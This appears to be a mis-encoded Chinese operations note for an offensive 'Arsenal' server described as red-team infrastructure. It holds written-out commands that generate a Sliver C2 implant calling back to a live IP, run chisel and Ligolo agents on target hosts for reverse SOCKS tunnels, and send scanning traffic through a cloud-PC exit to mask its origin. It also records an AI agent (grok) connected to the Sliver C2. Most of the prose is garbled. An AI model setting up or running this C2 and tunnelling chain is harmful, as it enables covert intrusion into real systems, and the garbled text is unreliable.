# Arsenal 鑺傜偣锛坬ingyun 路 45.32.52.156锛?
鏈妭鐐瑰凡浠庢棫涓氬姟锛坙uban-bot / postgres / V2bX / nginx / 鏃?frps锛夊叏闈㈡竻绌猴紝鏀归€犱负绾㈤槦婕旂粌鍩虹璁炬柦鑺傜偣銆?鏃ф暟鎹浠藉湪鏈湴锛歚C:\Users\88903\Desktop\qingyun-backup-20261226\`锛坙uban_sms.sql銆乹ingyun-configs.tgz锛夈€?
## 瑙勬牸涓庣櫥褰?
| 椤?| 鍊?|
|---|---|
| 涓绘満 | `root@45.32.52.156:22`锛坔ostname `qingyun`锛孶buntu 24.04锛?C / 955MB / 30G锛?|
| 鐧诲綍 | `ssh -i ~/.ssh/id_ed25519 root@45.32.52.156`锛堝凡绂佺敤瀵嗙爜鐧诲綍锛?|
| 鍑瘉鏂囦欢 | 鏈嶅姟鍣?`/opt/arsenal/CREDENTIALS.md`锛?00锛夛紱鏈湴澶囦唤 `C:\Users\88903\Desktop\qingyun-backup-20261226\weapon\CREDENTIALS.md` |

## 宸查儴缃叉湇鍔★紙鍧囦负 systemd 寮€鏈鸿嚜鍚級

| systemd 鏈嶅姟 | 绔彛 | 璇存槑 |
|---|---|---|
| `arsenal-frps` | 7000/tcp | frps 0.72.1锛屽己 token + 寮哄埗 TLS锛涘鎴风绀轰緥瑙?CREDENTIALS.md |
| `arsenal-chisel` | 8443/tcp | chisel 1.13.1锛孴LS + auth锛屽紑鍚?`--reverse --socks5`锛屾敮鎸?`R:1080:socks` 鍙嶅悜浠ｇ悊 |
| `arsenal-sliver` | 8888/tcp銆?43/tcp | Sliver 1.7.9 C2锛坢TLS 鐩戝惉 8888锛孒TTPS 鐩戝惉 443锛夛紝daemon 127.0.0.1:31337 |
| `arsenal-ligolo` | 11601/tcp | Ligolo-ng 0.9.3 proxy锛坄-selfcert -daemon`锛?|
| interactsh-server | 寰呭惎鐢?| 浜岃繘鍒?`/opt/arsenal/bin/interactsh-server`锛岄渶鑷湁鍩熷悕 NS 濮旀淳鍚庡惎鐢紙ufw 宸叉斁琛?53/80锛?|

浜岃繘鍒剁洰褰曪細`/opt/arsenal/bin/`锛坒rps銆乧hisel銆乻liver-server銆乻liver-client銆乴igolo-proxy銆乴igolo-agent銆乮nteractsh-server锛夈€?Sliver 鏁版嵁涓庢搷浣滈厤缃細`/root/.sliver`銆乣/opt/arsenal/sliver/mcp.cfg`銆乮mplants 杈撳嚭鐩綍 `/opt/arsenal/sliver/implants/`銆?
## 闃茬伀澧欎笌娌欑

- ufw 榛樿鎷掔粷鍏ョ珯锛屽凡鏀捐锛?2銆?0銆?43銆?000銆?443銆?888銆?1601/tcp 涓?53/tcp+udp銆?- Instabox `work` 娌欑鐧藉悕鍗曞凡鍔犲叆 `45.32.52.156/32`锛坄sudo /data/hexstrike/allow-target.sh list` 鍙锛夛紝宸蹭粠 hexstrike 瀹瑰櫒瀹炴祴 443/7000/8443/8888/11601 鍏ㄩ儴杩為€氥€?
## 甯哥敤鎿嶄綔

```bash
# 鏈嶅姟鐘舵€?systemctl status arsenal-frps arsenal-chisel arsenal-sliver arsenal-ligolo --no-pager

# Sliver 鎺у埗鍙帮紙鍗曟潯鍛戒护绠￠亾鎵ц锛?printf 'jobs\n' | /opt/arsenal/bin/sliver-client --config /opt/arsenal/sliver/mcp.cfg console

# 鐢熸垚 implant锛堟敞鎰忥細1G 鍐呭瓨鏈哄櫒缂栬瘧浼氬悆鎺夊叏閮ㄥ唴瀛樺鑷?OOM锛?# 寤鸿鍦ㄥ唴瀛?>=2G 鐨勬満鍣ㄧ敤鍚屼竴 mcp.cfg 杩炴帴 31337 鍚庣敓鎴愶紝鎴栦复鏃跺姞 swap锛?printf 'generate --mtls 45.32.52.156:8888 --os linux --arch amd64 --save /opt/arsenal/sliver/implants/agent\n' \
  | /opt/arsenal/bin/sliver-client --config /opt/arsenal/sliver/mcp.cfg console

# Sliver MCP锛堜緵 DSH / grok 閫氳繃 stdio 璋冪敤锛?/opt/arsenal/bin/sliver-client --config /opt/arsenal/sliver/mcp.cfg mcp

# chisel 瀹㈡埛绔紙鍦ㄧ洰鏍?璺虫澘鏈轰笂鍙嶅悜寮€ socks锛?chisel client -:<user>:<pass> --fingerprint <fp> https://45.32.52.156:8443 R:1080:socks

# ligolo agent锛堢洰鏍囨満锛?ligolo-agent -connect 45.32.52.156:11601 -ignore-cert
```

## 宸查獙璇佽兘鍔涳紙2026-12-26锛?
- **2G swap 宸插惎鐢?*锛歚/swapfile`锛坄/etc/fstab` 鎸佷箙鍖栵紝`vm.swappiness=30`锛夈€?- **Sliver implant 宸插疄娴嬫墦閫?*锛? 鏍?1G + swap 涓?`generate --mtls 45.32.52.156:8888 --os linux --arch amd64` 缂栬瘧绾?5 鍒?20 绉掞紝浜у嚭 `test-linux`锛?5MB锛屾湰鍦板浠?`...\weapon\test-linux`锛夈€?  鎶婅 implant 鎶曡繘 Instabox `work` 娌欑杩愯鍚庯紝Sliver 鎺у埗鍙版敹鍒?`CONFUSED_SCRAPER` 浼氳瘽锛坢tls锛屾潵婧?151.106.11.90锛岀姸鎬?ALIVE锛夛紝楠岃瘉瀹屾瘯宸叉竻鐞嗗苟鏉€鎺変細璇濄€?- **OOB 宸插彲鐢紙鍏叡 interactsh锛?*锛氭湇鍔″櫒瑁呬簡 `/opt/arsenal/bin/interactsh-client`锛岀敤 `-s oast.pro` 瀹炴祴 DNS+HTTP 鍥炶皟鍧囪兘鏀跺埌锛堟棩蹇楄褰曞埌鏉ユ簮 IP锛夈€傝嚜鏈夊煙鍚?OOB 寰?NS 濮旀淳锛歚actibot.net` NS 鍦?Cloudflare锛宍qy-quant.com` NS 鍦?julydns锛屽潎闇€闈㈡澘鏉冮檺娣诲姞 NS 璁板綍鍚庢墠鑳藉惎鍔?`interactsh-server`銆?- **implant 鐢熸垚娉ㄦ剰浜嬮」**锛氱紪璇戞湡闂村唴瀛樹細鎵撳埌 ~900M + 鐢?swap锛岃€楁椂 5 鍒嗛挓宸﹀彸锛涙湡闂村埆鍋氬叾瀹冮噸娲汇€俙test-linux` 鐢熸垚鍛戒护瑙佷笂鏂?console 绀轰緥锛堟浛鎹㈡枃浠跺悕鍗冲彲锛夈€?
## 鍥藉唴浜戠數鑴?SOCKS 鍑哄彛锛堝凡鎵撻€氾級

- 浜戠數鑴?Windows 涓婅繍琛?`frpc.exe`锛坮egistry 鍒?frps `wuying-exit`/10808锛屾潵婧?IP 8.157.2.84锛岄樋閲屼簯娣卞湷锛夊拰 `chisel.exe client --tls-ca ca.crt https://45.32.52.156:8443 R:1080:socks`锛堜簯鐢佃剳涓婄殑鍖咃細`http://45.32.52.156/chisel-win.zip`锛岃В鍘嬪悗鍙屽嚮 `start-chisel.bat`锛?*榛戞涓嶈兘鍏?*锛夈€?- 鏈嶅姟绔?`arsenal-chisel` 鏀跺埌鍙嶅悜 SOCKS 鍚庣洃鍚?`127.0.0.1:1080`锛涙柊澧?systemd `arsenal-socks-exit`锛坄socat TCP-LISTEN:1081 -> 127.0.0.1:1080`锛寀fw 宸叉斁琛?1081/tcp锛夈€?- 鐢ㄦ硶锛歨exstrike 瀹瑰櫒 / 鏈満閮藉彲浠?  ```bash
  curl --socks5-hostname 45.32.52.156:1081 http://ipinfo.io/json
  # 鍑哄彛 IP: 8.157.2.84 (Shenzhen, Alibaba Cloud, CN)
  ```
- 浠ｇ悊缁?nmap/ffuf/httpx 绛夊伐鍏锋椂鐩存帴鐢?`--proxy socks5://45.32.52.156:1081`锛坔ttpx/ffuf/nuclei锛夋垨 `proxychains` 閰?`socks5 45.32.52.156 1081`銆?
## 寰呭姙涓庢浛浠ｆ柟妗堬紙2026-12-26 鏇存柊锛?
- **宸ュ叿闈㈤暅鍍?*锛欼nstabox 褰撳墠鏄?free 濂楅锛宍/data` 纾佺洏鍥哄畾 20G锛坄instabox resize --disk` 瀵?free 璁″垝鏃犳晥锛夛紝褰撳墠宸茬敤 17G/鍓?2.7G锛宍docker build` 鍐欏眰鎶?`no space left on device`銆傚凡鏀圭敤鏃犻渶閲嶅缓闀滃儚鐨勬柟妗堬細
  - 鎶?`ligolo-proxy`銆乣ligolo-agent`銆乣interactsh-client` 瑁呰繘瀹夸富鏈烘寔涔呯洰褰?`/data/hexstrike-tools/bin`锛堝鍣ㄥ唴 `/opt/tools/bin`锛屽苟宸插湪杩愯涓殑瀹瑰櫒閲岃蒋閾惧埌 `/usr/local/bin`锛夈€?  - `scripts/run-hexstrike.sh` 宸插姞涓€琛岋細瀹瑰櫒鍚姩鍚庤嚜鍔ㄦ妸 `/opt/tools/bin/*` 杞摼杩?`/usr/local/bin`锛岄噸寤哄鍣ㄤ篃涓嶄涪銆?  - `docker/Dockerfile.arsenal` 淇濈暀锛岀瓑纾佺洏 >= 30G 鎴栧崌绾у椁愬悗鍐嶆瀯寤恒€?- **grok MCP 宸叉帴 Sliver**锛歚grok mcp add sliver -- ssh -i C:\Users\88903\.ssh\id_ed25519 ... root@45.32.52.156 "/opt/arsenal/bin/sliver-client --config /opt/arsenal/sliver/mcp.cfg mcp"`锛宍grok mcp doctor` 鏄剧ず sliver 鎻℃墜 OK銆佸彂鐜?11 涓伐鍏枫€?- **鑷湁鍩熷悕 OOB**锛氬湪 Cloudflare / julydns 闈㈡澘缁?`oob.<domain>` 娣诲姞 NS 鎸囧悜 45.32.52.156锛屽啀鍚姩 `interactsh-server -d oob.<domain> -ip 45.32.52.156 -t <token>`銆?- **浜戠數鑴戜腑杞?*锛氫簯鐢佃剳闇€鐢ㄦ柊 token 璧?frpc 杩炲洖 45.32.52.156:7000锛堝緟浣犲湪浜戠數鑴戜笂鎵ц锛夈€?
## 宸茬煡闄愬埗

- 1C1G锛歋liver 鏈嶅姟绌鸿浇浠?~40MB锛沗generate` 闇€渚濊禆 2G swap 涓旇€楁椂 ~5 鍒嗛挓銆?- 鍘?`frp.actibot.net` / 浜戠數鑴?`wuying-exit` 闅ч亾宸查殢鏃?frps 閰嶇疆娓呯悊锛涘闇€鎭㈠锛屽湪浜戠數鑴戠敤鏂扮増 frpc + 鏂?token 閲嶈繛 45.32.52.156:7000銆?- interactsh-server 鏈惎鍔細绛夎嚜鏈夊煙鍚?NS 濮旀淳鍚庡啀鍚敤锛堝叕鍏?`oast.pro` 宸插彲浣滀复鏃舵浛浠ｏ級銆
